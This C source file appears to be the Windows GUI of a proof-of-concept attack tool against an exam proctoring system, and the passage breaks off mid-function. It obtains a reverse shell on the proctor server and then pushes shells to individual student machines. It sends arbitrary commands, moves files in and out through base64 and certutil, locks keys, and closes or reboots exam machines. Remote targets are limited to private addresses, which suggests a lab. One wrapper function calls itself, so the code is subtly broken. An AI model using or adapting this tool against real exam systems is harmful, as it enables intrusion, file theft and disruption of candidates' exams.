#include "app.h"

/* ---- main window widgets / state ---- */
HWND g_main;
HWND g_log;
HWND g_ip, g_send, g_rdeploy;
HWND g2_refresh;
HWND g3_nofs;
HWND g3_count, g3_seat;
static HWND g_http, g_port, g_cmd, g_rrestore, g_files, g_scan;
static HWND g_tab;
static HWND *g_page[3];
static int g_pageN[3];
static int g_curPage = 0;
static HWND g2_list, g2_status, g2_push, g2_back, g2_log, g2_cmd, g2_send, g2_port;
static HWND g3_srvpath, g3_clipath, g3_log;
/* 文件管理目标：0=监考端 shell，1=考生 shell */
static int g_fmStudent = 0;
/* file manager state */
static HWND f_win, f_path, f_list, f_status;
static char f_cwd[MAX_PATH];

static int fm_exec(const char *cmd, char **out, DWORD timeoutMs) {
    return g_fmStudent ? stu_exec(cmd, out, timeoutMs)
                       : fm_exec(cmd, out, timeoutMs);
}

/* ---------------- file manager ---------------- */

enum { FL_BTN_UP = 2001, FL_BTN_REFRESH, FL_BTN_DOWN, FL_BTN_UPFILE, FL_BTN_CLOSE, FL_LIST = 2010, FL_PATH = 2020 };

static void fl_log(const char *s) {
    if (f_status) SetWindowTextA(f_status, zh(s));
}

/* "D:" -> "D:\\" so dir works on drive roots; leaves other paths alone. */
static void normalize_dir(char *p) {
    size_t n = strlen(p);
    if (n == 2 && p[1] == ':') { p[2] = '\\'; p[3] = 0; }
}

/* One level up, but stop at "C:\\" and at a bare root. */
static void up_one(char *p) {
    size_t n = strlen(p);
    char *s;
    if (n == 3 && p[1] == ':' && (p[2] == '\\' || p[2] == '/')) return;
    if (n <= 1) return;
    s = strrchr(p, '\\');
    if (!s) return;
    if (s == p) p[1] = 0;
    else *s = 0;
}

/* Run one listing command and append every real output line to the listbox.
 * The echoed command line and marker lines are skipped. */
static void fl_add_lines(const char *baseCmd, int isdir) {
    char cmd[1200], *buf = NULL, *line, *next;
    snprintf(cmd, sizeof(cmd), "%s & echo __END__", baseCmd);
    if (!fm_exec(cmd, &buf, 4000)) { free(buf); return; }
    line = buf;
    while (line && *line) {
        next = strpbrk(line, "\r\n");
        if (next) {
            *next++ = 0;
            while (*next == '\r' || *next == '\n') next++;
        }
        if (strstr(line, "dir /b") || strncmp(line, "__", 2) == 0 ||
            strstr(line, "系统找不到") || strstr(line, "File Not Found")) {
            line = next;
            continue;
        }
        /* drop the cmd.exe prompt ("D:\\...\\Bin>"), which contains the cwd */
        {
            size_t n = strlen(line);
            if (n && line[n - 1] == '>' && strstr(line, ":\\")) { line = next; continue; }
        }
        if (*line) {
            int i = (int)SendMessageA(f_list, LB_ADDSTRING, 0, (LPARAM)line);
            SendMessageA(f_list, LB_SETITEMDATA, i, isdir);
        }
        line = next;
    }
    free(buf);
}

static void fl_refresh(void) {
    char cmd[1024];
    SendMessageA(f_list, LB_RESETCONTENT, 0, 0);
    f_cwd[0] = 0;
    GetWindowTextA(f_path, f_cwd, sizeof(f_cwd));
    if (!f_cwd[0]) return;
    normalize_dir(f_cwd);
    SetWindowTextA(f_path, f_cwd);
    snprintf(cmd, sizeof(cmd), "dir /b /ad \"%s\" 2>nul", f_cwd);
    fl_add_lines(cmd, 1);
    snprintf(cmd, sizeof(cmd), "dir /b /a-d \"%s\" 2>nul", f_cwd);
    fl_add_lines(cmd, 0);
    fl_log("已列出");
}

static void fl_download(void) {
    int sel = (int)SendMessageA(f_list, LB_GETCURSEL, 0, 0);
    int isdir = 0, len;
    char name[512], remote[MAX_PATH], cmd[1400], *buf = NULL, *b, *e;
    unsigned char *data;
    DWORD n;
    OPENFILENAMEA ofn;
    char local[MAX_PATH] = "";

    if (sel == LB_ERR) { fl_log("请先选择一个文件"); return; }
    SendMessageA(f_list, LB_GETTEXT, sel, (LPARAM)name);
    isdir = (int)SendMessageA(f_list, LB_GETITEMDATA, sel, 0);
    if (isdir) { fl_log("这是目录，请双击进入"); return; }
    join_path(remote, f_cwd, name);
    snprintf(cmd, sizeof(cmd),
             "del \"%%TEMP%%\\ifit_dl.b64\" 2>nul & certutil -encode -f \"%s\" "
             "\"%%TEMP%%\\ifit_dl.b64\" >nul & type \"%%TEMP%%\\ifit_dl.b64\" & echo __END__",
             remote);
    if (!fm_exec(cmd, &buf, 15000)) { fl_log("下载超时（文件过大或命令不可用）"); free(buf); return; }
    b = strstr(buf, "-----BEGIN");
    e = strstr(buf, "-----END");
    if (!b || !e) { fl_log("服务器未返回 base64 数据"); free(buf); return; }
    b = strchr(b, '\n');
    if (b) b++;
    len = (int)(e - b);
    data = b64_decode(b, len, &n);
    free(buf);

    memset(&ofn, 0, sizeof(ofn));
    ofn.lStructSize = sizeof(ofn);
    ofn.hwndOwner = f_win;
    ofn.lpstrFile = local;
    ofn.nMaxFile = sizeof(local);
    ofn.lpstrFileTitle = name;
    ofn.Flags = OFN_OVERWRITEPROMPT | OFN_PATHMUSTEXIST;
    if (!GetSaveFileNameA(&ofn)) { free(data); return; }
    if (write_file(local, data, n)) {
        char msg[600];
        snprintf(msg, sizeof(msg), "已保存 %lu 字节", n);
        fl_log(msg);
    } else fl_log("保存失败");
    free(data);
}

static void fl_upload(void) {
    OPENFILENAMEA ofn;
    char local[MAX_PATH] = "";
    char name[300], remote[MAX_PATH], cmd[1400];
    unsigned char *data = NULL;
    DWORD n = 0;
    char *b64;
    char *line;
    int lines = 0;

    memset(&ofn, 0, sizeof(ofn));
    ofn.lStructSize = sizeof(ofn);
    ofn.hwndOwner = f_win;
    ofn.lpstrFile = local;
    ofn.nMaxFile = sizeof(local);
    ofn.Flags = OFN_FILEMUSTEXIST | OFN_PATHMUSTEXIST;
    if (!GetOpenFileNameA(&ofn)) return;
    if (!read_file(local, &data, &n)) { fl_log("读取本地文件失败"); return; }
    {
        const char *slash = strrchr(local, '\\');
        strncpy(name, slash ? slash + 1 : local, sizeof(name) - 1);
        name[sizeof(name) - 1] = 0;
    }
    join_path(remote, f_cwd, name);
    b64 = b64_encode(data, n, &n);
    free(data);

    snprintf(cmd, sizeof(cmd),
             "del \"%%TEMP%%\\ifit_up.b64\" 2>nul & echo -----BEGIN CERTIFICATE-----"
             "> \"%%TEMP%%\\ifit_up.b64\"");
    shell_send_cmd(cmd);
    Sleep(300);

    line = b64;
    while (*line) {
        char chunk[120], one[200];
        size_t take = strlen(line) > 76 ? 76 : strlen(line);
        memcpy(chunk, line, take);
        chunk[take] = 0;
        line += take;
        snprintf(one, sizeof(one), "echo %s>>\"%%TEMP%%\\ifit_up.b64\"", chunk);
        shell_send_cmd(one);
        lines++;
    }
    snprintf(cmd, sizeof(cmd),
             "echo -----END CERTIFICATE----->>\"%%TEMP%%\\ifit_up.b64\" & "
             "certutil -decode -f \"%%TEMP%%\\ifit_up.b64\" \"%s\" & echo __END__", remote);
    {
        char *buf = NULL;
        if (fm_exec(cmd, &buf, 20000)) fl_log("上传完成");
        else fl_log("上传可能失败（超时）");
        free(buf);
    }
    free(b64);
    (void)lines;
    fl_refresh();
}

static void fl_enter_dir(void) {
    int sel = (int)SendMessageA(f_list, LB_GETCURSEL, 0, 0);
    char name[512];
    if (sel == LB_ERR) return;
    if (!(int)SendMessageA(f_list, LB_GETITEMDATA, sel, 0)) { fl_download(); return; }
    SendMessageA(f_list, LB_GETTEXT, sel, (LPARAM)name);
    if (strcmp(name, "..") == 0) {
        up_one(f_cwd);
    } else {
        join_path(f_cwd, f_cwd, name);
    }
    SetWindowTextA(f_path, f_cwd);
    fl_refresh();
}

static LRESULT CALLBACK FileProc(HWND hwnd, UINT msg, WPARAM wp, LPARAM lp) {
    switch (msg) {
    case WM_CREATE:
        CreateWindowExA(0, "STATIC", zh("远程目录"), WS_CHILD | WS_VISIBLE,
                        10, 12, 60, 20, hwnd, NULL, NULL, NULL);
        f_path = CreateWindowExA(0, "EDIT", "C:\\", WS_CHILD | WS_VISIBLE | WS_BORDER | ES_AUTOHSCROLL,
                                 74, 10, 330, 24, hwnd, (HMENU)FL_PATH, NULL, NULL);
        CreateWindowExA(0, "BUTTON", zh("列出"), WS_CHILD | WS_VISIBLE,
                        410, 10, 60, 24, hwnd, (HMENU)FL_BTN_REFRESH, NULL, NULL);
        f_list = CreateWindowExA(0, "LISTBOX", "", WS_CHILD | WS_VISIBLE | WS_BORDER |
                                 WS_VSCROLL | LBS_NOTIFY, 10, 44, 460, 240, hwnd,
                                 (HMENU)FL_LIST, NULL, NULL);
        CreateWindowExA(0, "BUTTON", zh("上一级"), WS_CHILD | WS_VISIBLE,
                        10, 294, 76, 26, hwnd, (HMENU)FL_BTN_UP, NULL, NULL);
        CreateWindowExA(0, "BUTTON", zh("下载"), WS_CHILD | WS_VISIBLE,
                        94, 294, 76, 26, hwnd, (HMENU)FL_BTN_DOWN, NULL, NULL);
        CreateWindowExA(0, "BUTTON", zh("上传"), WS_CHILD | WS_VISIBLE,
                        178, 294, 76, 26, hwnd, (HMENU)FL_BTN_UPFILE, NULL, NULL);
        CreateWindowExA(0, "BUTTON", zh("关闭"), WS_CHILD | WS_VISIBLE,
                        394, 294, 76, 26, hwnd, (HMENU)FL_BTN_CLOSE, NULL, NULL);
        f_status = CreateWindowExA(0, "STATIC", "", WS_CHILD | WS_VISIBLE,
                                   10, 330, 460, 20, hwnd, NULL, NULL, NULL);
        return 0;
    case WM_COMMAND:
        switch (LOWORD(wp)) {
        case FL_BTN_REFRESH: fl_refresh(); return 0;
        case FL_BTN_UP:
            up_one(f_cwd);
            SetWindowTextA(f_path, f_cwd);
            fl_refresh();
            return 0;
        case FL_BTN_DOWN: fl_download(); return 0;
        case FL_BTN_UPFILE: fl_upload(); return 0;
        case FL_BTN_CLOSE: DestroyWindow(hwnd); return 0;
        }
        if (LOWORD(wp) == FL_LIST && HIWORD(wp) == LBN_DBLCLK) { fl_enter_dir(); return 0; }
        return 0;
    case WM_CLOSE:
        DestroyWindow(hwnd);
        return 0;
    case WM_DESTROY:
        f_win = NULL;
        EnableWindow(g_main, TRUE);
        SetForegroundWindow(g_main);
        return 0;
    }
    return DefWindowProcA(hwnd, msg, wp, lp);
}

static void open_file_manager(void) {
    WNDCLASSA wc;
    RECT r;
    MSG msg;
    if (g_shell == INVALID_SOCKET) { logmsg("[!] 请先建立 shell"); return; }
    if (f_win) return;
    memset(&wc, 0, sizeof(wc));
    wc.lpfnWndProc = FileProc;
    wc.hInstance = GetModuleHandle(NULL);
    wc.lpszClassName = "PocFileDlg";
    wc.hCursor = LoadCursor(NULL, IDC_ARROW);
    wc.hbrBackground = (HBRUSH)(COLOR_BTNFACE + 1);
    RegisterClassA(&wc);
    r.left = 0; r.top = 0; r.right = 482; r.bottom = 360;
    AdjustWindowRect(&r, WS_OVERLAPPED | WS_CAPTION | WS_SYSMENU, FALSE);
    f_win = CreateWindowExA(WS_EX_DLGMODALFRAME, "PocFileDlg", zh("远程文件管理"),
                            WS_OVERLAPPED | WS_CAPTION | WS_SYSMENU,
                            CW_USEDEFAULT, CW_USEDEFAULT,
                            r.right - r.left, r.bottom - r.top,
                            g_main, NULL, GetModuleHandle(NULL), NULL);
    if (!f_win) return;
    f_cwd[0] = 0;
    ShowWindow(f_win, SW_SHOW);
    UpdateWindow(f_win);
    EnableWindow(g_main, FALSE);
    SetWindowTextA(GetDlgItem(f_win, FL_PATH), "C:\\");
    fl_refresh();
    while (f_win && GetMessageA(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessageA(&msg);
    }
    if (!f_win) EnableWindow(g_main, TRUE);
}

/* Create a control and remember it in a tab page (hidden by default). */
static HWND mkp(int page, const char *cls, const char *txt, DWORD style,
                int x, int y, int w, int h, int id) {
    HWND hw = CreateWindowExA(0, cls, txt, WS_CHILD | style,
                              x, y, w, h, g_main, (HMENU)(INT_PTR)id, NULL, NULL);
    if (g_pageN[page] < 64) g_page[page][g_pageN[page]++] = hw;
    return hw;
}
static void update_page2(void) {
    int ready = (g_shell != INVALID_SOCKET);
    int sel = (int)SendMessageA(g2_list, LB_GETCURSEL, 0, 0);
    int online = 0;
    if (sel != LB_ERR && sel < g_stuN) online = g_stu[sel].online;

    EnableWindow(g2_refresh, ready);
    EnableWindow(g2_push, ready && g_stMode == 0 && online);
    EnableWindow(g2_back, g_stMode == 1);
    EnableWindow(g2_send, g_stMode == 1 && g_student != INVALID_SOCKET);
    if (!ready)
        SetWindowTextA(g2_status, zh("不可用：请先在“监考端”页成功反弹 shell"));
    else if (g_stMode == 1) {
        if (g_student == INVALID_SOCKET)
            SetWindowTextA(g2_status, zh("考生 shell 未连接"));
        else if (g_stuCur >= 0 && g_stuCur < g_stuN) {
            char line[320];
            snprintf(line, sizeof(line), "已连接：%s | 座位 %s | IP %s | MAC %s",
                     g_stu[g_stuCur].name, g_stu[g_stuCur].seat,
                     g_stu[g_stuCur].ip, g_stu[g_stuCur].mac);
            SetWindowTextA(g2_status, zh(line));
        } else
            SetWindowTextA(g2_status, zh("已连接考生 shell，输入命令后点“发送”"));
    } else
        SetWindowTextA(g2_status, zh("已就绪：刷新名单后选择考生下发"));
}
/* 当前要操作的考生：shell 模式下用已连接的考生，否则用列表选中项。 */
static int selected_student(void) {
    int sel;
    if (g_stMode == 1 && g_stuCur >= 0 && g_stuCur < g_stuN) return g_stuCur;
    sel = (int)SendMessageA(g2_list, LB_GETCURSEL, 0, 0);
    if (sel == LB_ERR || sel < 0 || sel >= g_stuN) return -1;
    return sel;
}
static void show_stu_mode(int shellMode) {
    g_stMode = shellMode;
    ShowWindow(g2_list, shellMode ? SW_HIDE : SW_SHOW);
    ShowWindow(g2_push, shellMode ? SW_HIDE : SW_SHOW);
    ShowWindow(g2_refresh, shellMode ? SW_HIDE : SW_SHOW);
    ShowWindow(g2_port, shellMode ? SW_HIDE : SW_SHOW);
    ShowWindow(g2_back, shellMode ? SW_SHOW : SW_HIDE);
    ShowWindow(g2_cmd, shellMode ? SW_SHOW : SW_HIDE);
    ShowWindow(g2_send, shellMode ? SW_SHOW : SW_HIDE);
    update_page2();
}
static void show_page(int page) {
    int i;
    g_curPage = page;
    for (i = 0; i < 3; i++) {
        int k;
        for (k = 0; k < g_pageN[i]; k++)
            ShowWindow(g_page[i][k], i == page ? SW_SHOW : SW_HIDE);
    }
    if (page == 1) { show_stu_mode(g_stMode); update_page2(); }
    if (page == 2) InvalidateRect(g3_log, NULL, TRUE);
}
void read_ports(void) {
    char hp[16], sp[16];
    GetWindowTextA(g_http, hp, sizeof(hp));
    GetWindowTextA(g_port, sp, sizeof(sp));
    g_httpPort = (unsigned short)atoi(hp);
    g_shellPort = (unsigned short)atoi(sp);
    if (!g_httpPort) g_httpPort = 8091;
    if (!g_shellPort) g_shellPort = 4444;
}
LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wp, LPARAM lp) {
    switch (msg) {
    case WM_CREATE: {
        int i;
        TCITEM tie;
        g_main = hwnd;
        g_page[0] = calloc(64, sizeof(HWND));
        g_page[1] = calloc(64, sizeof(HWND));
        g_page[2] = calloc(64, sizeof(HWND));
        SetTimer(hwnd, 7, 5000, NULL);   /* 心跳：防止考生 shell 半死不断开 */

        g_tab = CreateWindowExA(0, WC_TABCONTROL, "",
                                WS_CHILD | WS_VISIBLE | TCS_TABS,
                                8, 8, 624, 456, hwnd, (HMENU)ID_TAB, NULL, NULL);
        memset(&tie, 0, sizeof(tie));
        tie.mask = TCIF_TEXT;
        tie.pszText = (char *)zh("监考端"); TabCtrl_InsertItem(g_tab, 0, &tie);
        tie.pszText = (char *)zh("考生端"); TabCtrl_InsertItem(g_tab, 1, &tie);
        tie.pszText = (char *)zh("本地部署"); TabCtrl_InsertItem(g_tab, 2, &tie);

        /* ---- page 0: 监考端 (existing feature set) ---- */
        mkp(0, "STATIC", zh("目标IP"), 0, 10, 52, 44, 20, 0);
        g_ip = mkp(0, "EDIT", "127.0.0.1", WS_BORDER | ES_AUTOHSCROLL, 56, 50, 118, 22, ID_IP);
        mkp(0, "STATIC", "HTTP", 0, 186, 52, 34, 20, 0);
        g_http = mkp(0, "EDIT", "8091", WS_BORDER | ES_NUMBER, 222, 50, 52, 22, ID_HTTP);
        mkp(0, "STATIC", zh("回连端口"), 0, 286, 52, 56, 20, 0);
        g_port = mkp(0, "EDIT", "4444", WS_BORDER | ES_NUMBER, 344, 50, 52, 22, ID_PORT);
        g_scan = mkp(0, "BUTTON", zh("扫描"), BS_PUSHBUTTON, 402, 50, 62, 22, ID_SCAN);

        mkp(0, "STATIC", zh("IP 模式"), 0, 10, 82, 80, 18, 0);
        g_rdeploy = mkp(0, "BUTTON", zh("远程部署"), BS_PUSHBUTTON, 10, 102, 100, 26, ID_REMOTE_DEPLOY);
        g_rrestore = mkp(0, "BUTTON", zh("远程还原"), BS_PUSHBUTTON, 118, 102, 100, 26, ID_REMOTE_RESTORE);

        g_files = mkp(0, "BUTTON", zh("文件管理（下载/上传）"), BS_PUSHBUTTON, 10, 170, 132, 26, ID_FILES);

        g_log = mkp(0, "EDIT", "", WS_BORDER | ES_MULTILINE | ES_READONLY | WS_VSCROLL | ES_AUTOVSCROLL,
                    8, 204, 600, 200, ID_LOG);
        g_cmd = mkp(0, "EDIT", "", WS_BORDER | ES_AUTOHSCROLL, 8, 412, 500, 26, ID_CMD);
        g_send = mkp(0, "BUTTON", zh("发送"), BS_PUSHBUTTON, 516, 412, 92, 26, ID_SEND);
        EnableWindow(g_send, FALSE);

        /* ---- page 1: 考生端 ---- */
        g2_status = mkp(1, "STATIC", zh("不可用：请先在“监考端”页成功反弹 shell"),
                        0, 10, 52, 350, 20, ID2_STATUS);
        mkp(1, "STATIC", zh("学生端口"), 0, 368, 52, 56, 20, 0);
        g2_port = mkp(1, "EDIT", "4445", WS_BORDER | ES_NUMBER, 428, 50, 54, 22, ID2_PORT);
        g2_refresh = mkp(1, "BUTTON", zh("刷新名单"), BS_PUSHBUTTON, 494, 50, 94, 24, ID2_REFRESH);
        g2_list = mkp(1, "LISTBOX", "", WS_BORDER | WS_VSCROLL | LBS_NOTIFY,
                      8, 82, 600, 196, ID2_LIST);
        g2_push = mkp(1, "BUTTON", zh("对该考生下发 shell"), BS_PUSHBUTTON, 8, 286, 120, 26, ID2_PUSH);
        g2_back = mkp(1, "BUTTON", zh("返回列表"), BS_PUSHBUTTON, 132, 286, 84, 26, ID2_BACK);
        mkp(1, "BUTTON", zh("文件管理"), BS_PUSHBUTTON, 220, 286, 76, 26, ID2_FILES);
        mkp(1, "BUTTON", zh("锁Win键"), BS_PUSHBUTTON, 300, 286, 58, 26, ID2_LOCK);
        mkp(1, "BUTTON", zh("解Win键"), BS_PUSHBUTTON, 362, 286, 58, 26, ID2_UNLOCK);
        mkp(1, "BUTTON", zh("关闭端"), BS_PUSHBUTTON, 424, 286, 72, 26, ID2_CLOSE);
        mkp(1, "BUTTON", zh("重启"), BS_PUSHBUTTON, 500, 286, 56, 26, ID2_RESTART);
        g2_log = mkp(1, "EDIT", "", WS_BORDER | ES_MULTILINE | ES_READONLY | WS_VSCROLL | ES_AUTOVSCROLL,
                     8, 320, 600, 112, ID2_LOG);
        g2_cmd = mkp(1, "EDIT", "", WS_BORDER | ES_AUTOHSCROLL, 8, 440, 500, 26, ID2_CMD);
        g2_send = mkp(1, "BUTTON", zh("发送"), BS_PUSHBUTTON, 516, 440, 92, 26, ID2_SEND);
        EnableWindow(g2_refresh, FALSE);
        EnableWindow(g2_push, FALSE);
        EnableWindow(g2_back, FALSE);
        EnableWindow(g2_send, FALSE);

        /* ---- page 2: 本地部署 ---- */
        mkp(2, "STATIC", zh("监考端"), 0, 10, 52, 80, 18, 0);
        mkp(2, "BUTTON", zh("选择监考端目录"), BS_PUSHBUTTON, 10, 74, 130, 26, ID3_SRV_DIR);
        g3_srvpath = mkp(2, "STATIC", zh("（未选择）"), 0, 150, 80, 460, 18, 0);
        mkp(2, "BUTTON", zh("启动监考端"), BS_PUSHBUTTON, 10, 106, 110, 26, ID3_SRV_START);
        mkp(2, "BUTTON", zh("停止监考端"), BS_PUSHBUTTON, 128, 106, 110, 26, ID3_SRV_STOP);

        mkp(2, "STATIC", zh("考生端"), 0, 10, 146, 80, 18, 0);
        mkp(2, "BUTTON", zh("选择考生端目录"), BS_PUSHBUTTON, 10, 168, 130, 26, ID3_CLI_DIR);
        g3_clipath = mkp(2, "STATIC", zh("（未选择）"), 0, 150, 174, 460, 18, 0);
        mkp(2, "STATIC", zh("实例数"), 0, 10, 204, 44, 18, 0);
        g3_count = mkp(2, "EDIT", "1", WS_BORDER | ES_NUMBER, 60, 202, 44, 22, ID3_COUNT);
        mkp(2, "STATIC", zh("起始座位"), 0, 116, 204, 60, 18, 0);
        g3_seat = mkp(2, "EDIT", "1", WS_BORDER | ES_NUMBER, 182, 202, 44, 22, ID3_SEAT);
        mkp(2, "BUTTON", zh("启动考生端"), BS_PUSHBUTTON, 240, 202, 96, 26, ID3_CLI_START);
        mkp(2, "BUTTON", zh("停止考生端"), BS_PUSHBUTTON, 340, 202, 96, 26, ID3_CLI_STOP);
        mkp(2, "BUTTON", zh("快速拉起虚拟考试"), BS_PUSHBUTTON, 440, 202, 150, 26, ID3_QUICK);
        g3_nofs = mkp(2, "BUTTON", zh("取消强制全屏（外部窗口调整）"), BS_AUTOCHECKBOX,
                      10, 236, 220, 22, ID3_NOFS);
        mkp(2, "BUTTON", zh("导出所有日志(zip)"), BS_PUSHBUTTON,
            240, 234, 160, 26, ID3_EXPORT);
        g3_log = mkp(2, "EDIT", "", WS_BORDER | ES_MULTILINE | ES_READONLY | WS_VSCROLL | ES_AUTOVSCROLL,
                     8, 262, 600, 170, ID3_LOG);

        for (i = 0; i < 3; i++) {
            int k;
            for (k = 0; k < g_pageN[i]; k++) ShowWindow(g_page[i][k], i == 0 ? SW_SHOW : SW_HIDE);
        }
        g_curPage = 0;
        return 0;
    }

    case WM_LOGLINE:
        SendMessageA(g_log, EM_SETSEL, (WPARAM)-1, (LPARAM)-1);
        SendMessageA(g_log, EM_REPLACESEL, FALSE, lp);
        free((void *)lp);
        return 0;

    case WM_SHELLOUT: {
        const char *z = u8_or_acp((const char *)lp);
        flog((const char *)lp);
        SendMessageA(g_log, EM_SETSEL, (WPARAM)-1, (LPARAM)-1);
        SendMessageA(g_log, EM_REPLACESEL, FALSE, (LPARAM)"\r\n");
        SendMessageA(g_log, EM_REPLACESEL, FALSE, (LPARAM)z);
        free((void *)lp);
        return 0;
    }

    case WM_SHELLDOWN:
        EnableWindow(g_send, FALSE);
        EnableWindow(g_rdeploy, TRUE);
        if (g_curPage == 1) { show_stu_mode(0); update_page2(); }
        return 0;

    case WM_SCANIP:
        if (wp && lp) {
            SetWindowTextA(g_ip, (const char *)lp);
            free((void *)lp);
        }
        EnableWindow(g_scan, TRUE);
        return 0;

    case WM_NOTIFY:
        if (((NMHDR *)lp)->idFrom == ID_TAB && ((NMHDR *)lp)->code == TCN_SELCHANGE) {
            int sel = TabCtrl_GetCurSel(g_tab);
            if (sel >= 0 && sel < 3) show_page(sel);
        }
        return 0;

    case WM_STUDENTLIST: {
        int i;
        SendMessageA(g2_list, LB_RESETCONTENT, 0, 0);
        for (i = 0; i < g_stuN; i++) {
            char line[400], *z;
            snprintf(line, sizeof(line), "%s  |  座位 %s  |  %s  |  %s%s",
                     g_stu[i].name, g_stu[i].seat,
                     g_stu[i].ip[0] ? g_stu[i].ip : "-", g_stu[i].mac,
                     g_stu[i].online ? "" : "  [离线]");
            z = (char *)zh(line);
            SendMessageA(g2_list, LB_ADDSTRING, 0, (LPARAM)z);
        }
        update_page2();
        return 0;
    }

    case WM_STUDENTOK:
        show_stu_mode(1);
        stu_log("[+] 学生 shell 已连接");
        CreateThread(NULL, 0, student_recv, NULL, 0, NULL);
        return 0;

    case WM_STUDENTOUT:
        SendMessageA(g2_log, EM_SETSEL, (WPARAM)-1, (LPARAM)-1);
        SendMessageA(g2_log, EM_REPLACESEL, FALSE, (LPARAM)"\r\n");
        SendMessageA(g2_log, EM_REPLACESEL, FALSE, (LPARAM)u8_or_acp((const char *)lp));
        free((void *)lp);
        return 0;

    case WM_STUDENTBACK:
        g_stuCur = -1;
        show_stu_mode(0);
        return 0;

    case WM_TIMER:
        if (wp == 7 && g_stMode == 1 && g_student != INVALID_SOCKET) {
            if (send(g_student, "__HB__\r\n", 8, 0) <= 0) {
                SOCKET s = g_student;
                g_student = INVALID_SOCKET;
                closesocket(s);
                PostMessageA(hwnd, WM_STUDENTBACK, 0, 0);
            }
        }
        return 0;

    case WM_STATUS2:
        SetWindowTextA(g2_status, zh((const char *)lp));
        free((void *)lp);
        return 0;

    case WM_STATUS3:
        SendMessageA(g3_log, EM_SETSEL, (WPARAM)-1, (LPARAM)-1);
        SendMessageA(g3_log, EM_REPLACESEL, FALSE, (LPARAM)"\r\n");
        SendMessageA(g3_log, EM_REPLACESEL, FALSE, (LPARAM)zh((const char *)lp));
        free((void *)lp);
        return 0;

    case WM_SHELLOK:
        if (g_curPage == 1) update_page2();
        return 0;

    case WM_COMMAND:
        switch (LOWORD(wp)) {
        case ID_LOCAL_DEPLOY: {
            char ip[64];
            read_ports();
            GetWindowTextA(g_ip, ip, sizeof(ip));
            g_targetIp = inet_addr(ip);
            if (g_targetIp == INADDR_NONE || !private_ip(g_targetIp))
                g_targetIp = inet_addr("127.0.0.1");
            if (!server_ok() && !g_serverRoot[0]) {
                if (!pick_root()) { logmsg("[!] 未选择服务端目录"); return 0; }
            }
            g_deployLocal = 1;
            CreateThread(NULL, 0, deploy_local_thread, NULL, 0, NULL);
            return 0;
        }
        case ID_REMOTE_DEPLOY: {
            char ip[64];
            GetWindowTextA(g_ip, ip, sizeof(ip));
            g_targetIp = inet_addr(ip);
            if (g_targetIp == INADDR_NONE || !private_ip(g_targetIp)) {
                logmsg("[!] %s 被拒绝：仅支持 127/10/172.16-31/192.168", ip);
                return 0;
            }
            read_ports();
            EnableWindow(g_rdeploy, FALSE);
            g_deployLocal = 0;
            CreateThread(NULL, 0, deploy_remote_thread, NULL, 0, NULL);
            return 0;
        }
        case ID_REMOTE_RESTORE: {
            char ip[64];
            read_ports();
            GetWindowTextA(g_ip, ip, sizeof(ip));
            g_targetIp = inet_addr(ip);
            if (g_targetIp == INADDR_NONE || !private_ip(g_targetIp)) {
                logmsg("[!] %s 被拒绝：仅支持 127/10/172.16-31/192.168", ip);
                return 0;
            }
            CreateThread(NULL, 0, restore_remote_thread, NULL, 0, NULL);
            return 0;
        }
        case ID_STOP:
            CreateThread(NULL, 0, stop_server_thread, NULL, 0, NULL);
            return 0;
        case ID_SCAN:
            read_ports();
            EnableWindow(g_scan, FALSE);
            CreateThread(NULL, 0, scan_thread, NULL, 0, NULL);
            return 0;
        case ID_FILES:
            g_fmStudent = 0;
            open_file_manager();
            return 0;
        case ID_SEND: {
            char cmd[1024];
            GetWindowTextA(g_cmd, cmd, sizeof(cmd));
            if (cmd[0]) {
                shell_send_cmd(cmd);
                SetWindowTextA(g_cmd, "");
            }
            return 0;
        }

        /* ---- 考生端 ---- */
        case ID2_REFRESH: {
            char p[16];
            if (g_shell == INVALID_SOCKET) { status2("不可用：请先成功反弹 shell"); return 0; }
            read_ports();
            GetWindowTextA(g2_port, p, sizeof(p));
            g_studentPort = (unsigned short)atoi(p);
            if (!g_studentPort) g_studentPort = 4445;
            EnableWindow(g2_refresh, FALSE);
            status2("正在读取考生名单 ...");
            CreateThread(NULL, 0, refresh_students_thread, NULL, 0, NULL);
            return 0;
        }
        case ID2_LIST:
            if (HIWORD(wp) == LBN_SELCHANGE) update_page2();
            return 0;
        case ID2_PUSH: {
            int sel = (int)SendMessageA(g2_list, LB_GETCURSEL, 0, 0);
            char p[16];
            if (g_shell == INVALID_SOCKET) { status2("不可用：请先成功反弹 shell"); return 0; }
            if (sel == LB_ERR || sel >= g_stuN) { stu_log("[!] 请先选择一个考生"); return 0; }
            if (!g_stu[sel].online) { stu_log("[!] 该考生不在线（无 agent 连接）"); return 0; }
            GetWindowTextA(g2_port, p, sizeof(p));
            g_studentPort = (unsigned short)atoi(p);
            if (!g_studentPort) g_studentPort = 4445;
            {
                stu_cancel();          /* 关掉上一次残留的监听/连接，保证能重新连 */
                g_stuCur = sel;
            }
            SetWindowTextA(g2_log, "");
            show_stu_mode(1);
            CreateThread(NULL, 0, push_student_thread, (LPVOID)(INT_PTR)sel, 0, NULL);
            return 0;
        }
        case ID2_BACK: {
            stu_cancel();
            g_stuCur = -1;
            show_stu_mode(0);
            return 0;
        }
        case ID2_FILES:
            if (g_stMode != 1 || g_student == INVALID_SOCKET) {
                stu_log("[!] 请先连上考生 shell");
                return 0;
            }
            g_fmStudent = 1;
            open_file_manager();
            return 0;
        case ID2_LOCK:
            push_client_async(selected_student(), 1005, "锁定Win键");
            return 0;
        case ID2_UNLOCK:
            push_client_async(selected_student(), 1006, "解除Win键锁定");
            return 0;
        case ID2_CLOSE: {
            int sel = selected_student();
            char m[220];
            if (sel < 0) { stu_log("[!] 请先选择一个考生"); return 0; }
            snprintf(m, sizeof(m), "关闭考生端：%s（座位 %s）？", g_stu[sel].name, g_stu[sel].seat);
            if (MessageBoxA(g_main, zh(m), zh("确认"), MB_YESNO | MB_ICONWARNING) != IDYES)
                return 0;
            push_client_async(sel, 1002, "关闭考生端程序");
            return 0;
        }
        case ID2_RESTART: {
            int sel = selected_student();
            char m[220];
            if (sel < 0) { stu_log("[!] 请先选择一个考生"); return 0; }
            snprintf(m, sizeof(m), "重启考试机：%s（座位 %s）？", g_stu[sel].name, g_stu[sel].seat);
            if (MessageBoxA(g_main, zh(m), zh("确认"), MB_YESNO | MB_ICONWARNING) != IDYES)
                return 0;
            push_client_async(sel, 1004, "重启考试机");
            return 0;
        }
        case ID2_SEND: {
            char cmd[1024];
            GetWindowTextA(g2_cmd, cmd, sizeof(cmd));
            if (cmd[0]) {
